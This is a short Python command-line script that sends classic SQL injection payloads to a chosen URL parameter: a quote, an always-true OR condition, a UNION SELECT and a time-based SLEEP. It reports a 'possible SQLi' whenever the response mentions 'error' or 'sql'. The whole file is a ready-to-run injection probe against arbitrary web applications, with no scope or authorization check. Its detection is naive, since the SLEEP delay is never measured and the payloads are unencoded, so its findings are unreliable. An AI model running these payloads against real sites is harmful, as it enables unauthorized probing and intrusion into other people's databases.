#!/usr/bin/env python3
import requests
import sys

def scan_sqli(url, param):
    payloads = ["'", "' OR '1'='1", "' UNION SELECT 1,2,3--", "' AND SLEEP(5)--"]
    for payload in payloads:
        test_url = f"{url}?{param}={payload}"
        try:
            r = requests.get(test_url, timeout=5)
            if "error" in r.text.lower() or "sql" in r.text.lower():
                print(f"[!] Possible SQLi at {test_url}")
            else:
                print(f"[.] {test_url} seems safe")
        except:
            print(f"[-] Error connecting to {test_url}")
    print("Scan completed.")

if __name__ == "__main__":
    if len(sys.argv) != 3:
        print("Usage: python auto_sqli_scanner.py <url> <param>")
        sys.exit(1)
    scan_sqli(sys.argv[1], sys.argv[2])
